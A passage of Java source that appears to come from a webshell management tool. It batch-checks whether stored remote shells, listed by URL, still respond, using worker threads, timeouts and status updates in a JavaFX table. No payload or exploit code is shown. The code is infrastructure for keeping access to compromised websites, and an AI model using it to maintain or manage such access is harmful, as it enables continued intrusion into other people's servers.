                        if (completedFuture != null) {
                            AliveCheckTarget finishedTarget = pendingTaskMap.remove(completedFuture);
                            submitTimeMap.remove(completedFuture);
                            if (finishedTarget == null) {
                                continue;
                            }
                            AliveCheckResult scanResult = getAliveCheckResult(completedFuture, finishedTarget);
                            if (scanResult.isAlive()) {
                                aliveCount++;
                            } else {
                                deadCount++;
                            }
                            completedCount++;
                            applyAliveCheckResult(scanResult, completedCount, total);
                            continue;
                        }
                        long currentTime = System.currentTimeMillis();
                        List<Future<AliveCheckResult>> timeoutTasks = new ArrayList<>();
                        for (Map.Entry<Future<AliveCheckResult>, Long> entry : submitTimeMap.entrySet()) {
                            if (currentTime - entry.getValue().longValue() >= SHELL_ALIVE_SCAN_TIMEOUT_MILLIS) {
                                timeoutTasks.add(entry.getKey());
                            }
                        }
                        for (Future<AliveCheckResult> timeoutTask : timeoutTasks) {
                            AliveCheckTarget timeoutTarget = pendingTaskMap.remove(timeoutTask);
                            submitTimeMap.remove(timeoutTask);
                            if (timeoutTarget == null) {
                                continue;
                            }
                            timeoutTask.cancel(true);
                            AliveCheckResult timeoutResult = AliveCheckResult.dead(timeoutTarget.getShellID(), timeoutTarget.getShellUrl(), timeoutTarget.getShellRow(), true);
                            deadCount++;
                            timeoutCount++;
                            completedCount++;
                            applyAliveCheckResult(timeoutResult, completedCount, total);
                        }
                    }
                }
                int finalAliveCount = aliveCount;
                int finalDeadCount = deadCount;
                int finalTimeoutCount = timeoutCount;
                Platform.runLater(() -> {
                    finishAliveCheck(total, finalAliveCount, finalDeadCount, finalTimeoutCount);
                });
            } catch (Exception e2) {
                Platform.runLater(() -> {
                    finishAliveCheckWithError(e2.getMessage());
                });
            } finally {
                if (scanExecutor != null) {
                    scanExecutor.shutdownNow();
                }
            }
        };
        Thread worker = new Thread(runner, "ShellAliveCheckWorker");
        worker.setDaemon(true);
        worker.start();
    }

    /**
     * 构建 buildAliveCheckTarget 相关数据或状态。
     *
     * @param shellRow shellRow 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private AliveCheckTarget buildAliveCheckTarget(ArrayList<SimpleStringProperty> shellRow) throws Exception {
        int shellID = getShellID(shellRow);
        String shellUrl = getShellUrl(shellRow);
        JSONObject shellEntity = this.shellManager.findShell(shellID);
        return new AliveCheckTarget(shellID, shellUrl, shellRow, shellEntity);
    }

    /**
     * 检查 checkShellAlive 相关数据或状态。
     *
     * @param target target 参数
     * @return 处理后的结果数据
     */
    private AliveCheckResult checkShellAlive(AliveCheckTarget target) {
        try {
            ShellService shellService = new ShellService(target.getShellEntity());
            shellService.doConnect();
            return AliveCheckResult.alive(target.getShellID(), target.getShellUrl(), target.getShellRow());
        } catch (Exception e) {
            return AliveCheckResult.dead(target.getShellID(), target.getShellUrl(), target.getShellRow(), false);
        }
    }

    /**
     * 获取 getAliveCheckResult 相关数据或状态。
     *
     * @param future future 参数
     * @param target target 参数
     * @return 处理后的结果数据
     */
    private AliveCheckResult getAliveCheckResult(Future<AliveCheckResult> future, AliveCheckTarget target) {
        try {
            return future.get();
        } catch (Exception e) {
            return AliveCheckResult.dead(target.getShellID(), target.getShellUrl(), target.getShellRow(), false);
        }
    }

    /**
     * 处理 applyAliveCheckResult 业务逻辑。
     *
     * @param scanResult scanResult 参数
     * @param completedCount completedCount 参数
     * @param total total 参数
     */
    private void applyAliveCheckResult(AliveCheckResult scanResult, int completedCount, int total) {
        int shellStatus = scanResult.isAlive() ? Constants.SHELL_STATUS_ALIVE : Constants.SHELL_STATUS_DEAD;
        try {
            this.shellManager.setShellStatus(scanResult.getShellID(), shellStatus);
        } catch (Exception e) {
        }
        Platform.runLater(() -> {
            ((StringProperty) scanResult.getShellRow().get(this.COL_INDEX_STATUS)).setValue(String.valueOf(shellStatus));
            this.statusLabel.setText(String.format("正在检测:%s(%d/%d)", scanResult.getShellUrl(), Integer.valueOf(completedCount), Integer.valueOf(total)));
        });
    }

    /**
     * 处理 finishAliveCheck 业务逻辑。
     *
     * @param total total 参数
     * @param aliveCount aliveCount 参数
     * @param deadCount deadCount 参数
     * @param timeoutCount timeoutCount 参数
     */
    private void finishAliveCheck(int total, int aliveCount, int deadCount, int timeoutCount) {
        this.aliveCheckRunning = false;
        this.checkAliveBtn.setDisable(false);
        this.statusLabel.setText(String.format("批量检测完成，存活%d，失联%d。", Integer.valueOf(aliveCount), Integer.valueOf(deadCount)));
        String timeoutMessage = timeoutCount > 0 ? String.format("，其中超时%d个", Integer.valueOf(timeoutCount)) : "";
        Utils.showInfoMessage("提示", String.format("批量检测完成，共%d个站点，存活%d个，失联%d个%s。", Integer.valueOf(total), Integer.valueOf(aliveCount), Integer.valueOf(deadCount), timeoutMessage));
    }

    /**
     * 处理 finishAliveCheckWithError 业务逻辑。
     *
     * @param errorMessage errorMessage 参数
     */
    private void finishAliveCheckWithError(String errorMessage) {
        this.aliveCheckRunning = false;
        this.checkAliveBtn.setDisable(false);
        this.statusLabel.setText("批量检测失败。");
        Utils.showErrorMessage("错误", "批量检测失败：" + errorMessage);
    }

    /**
     * 获取 getSelectedShellID 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private String getSelectedShellID() {
        return ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
    }

    /**
     * 获取 getShellID 相关数据或状态。
     *
     * @param item item 参数
     * @return 处理后的结果数据
     */
    private int getShellID(ArrayList<SimpleStringProperty> item) {
        return Integer.parseInt(item.get(this.COL_INDEX_ID).getValue());
    }

    /**
     * 获取 getShellUrl 相关数据或状态。
     *
     * @param item item 参数
     * @return 处理后的结果数据
     */
    private String getShellUrl(ArrayList<SimpleStringProperty> item) {
        return item.get(this.COL_INDEX_URL).getValue();
    }

    /**
     * 封装存活检测目标。
     */
    private static class AliveCheckTarget {
        private final int shellID;
        private final String shellUrl;
        private final ArrayList<SimpleStringProperty> shellRow;
        private final JSONObject shellEntity;

        private AliveCheckTarget(int shellID, String shellUrl, ArrayList<SimpleStringProperty> shellRow, JSONObject shellEntity) {
            this.shellID = shellID;
            this.shellUrl = shellUrl;
            this.shellRow = shellRow;
            this.shellEntity = shellEntity;
        }

        private int getShellID() {
            return this.shellID;
        }

        private String getShellUrl() {
            return this.shellUrl;
        }

        private ArrayList<SimpleStringProperty> getShellRow() {
            return this.shellRow;
        }

        private JSONObject getShellEntity() {
            return this.shellEntity;
        }
    }

    /**
     * 封装存活检测结果。
     */
    private static class AliveCheckResult {
        private final int shellID;
        private final String shellUrl;
        private final ArrayList<SimpleStringProperty> shellRow;
        private final boolean alive;
        private final boolean timeout;

        private AliveCheckResult(int shellID, String shellUrl, ArrayList<SimpleStringProperty> shellRow, boolean alive, boolean timeout) {
            this.shellID = shellID;
            this.shellUrl = shellUrl;
            this.shellRow = shellRow;
            this.alive = alive;
            this.timeout = timeout;
        }

        /**
         * 处理 alive 业务逻辑。
         *
         * @param shellID shellID 参数
         * @param shellUrl shellUrl 参数
         * @param shellRow shellRow 参数
         * @return 处理后的结果数据
         */
        private static AliveCheckResult alive(int shellID, String shellUrl, ArrayList<SimpleStringProperty> shellRow) {
            return new AliveCheckResult(shellID, shellUrl, shellRow, true, false);
        }

        /**
         * 处理 dead 业务逻辑。
         *
         * @param shellID shellID 参数
         * @param shellUrl shellUrl 参数
         * @param shellRow shellRow 参数
         * @param timeout timeout 参数
         * @return 处理后的结果数据
         */
        private static AliveCheckResult dead(int shellID, String shellUrl, ArrayList<SimpleStringProperty> shellRow, boolean timeout) {
            return new AliveCheckResult(shellID, shellUrl, shellRow, false, timeout);
        }

        private int getShellID() {
            return this.shellID;
        }

        private String getShellUrl() {
            return this.shellUrl;
        }

        private ArrayList<SimpleStringProperty> getShellRow() {
            return this.shellRow;
        }

        private boolean isAlive() {
            return this.alive;
        }

        private boolean isTimeout() {
            return this.timeout;
        }
    }
}
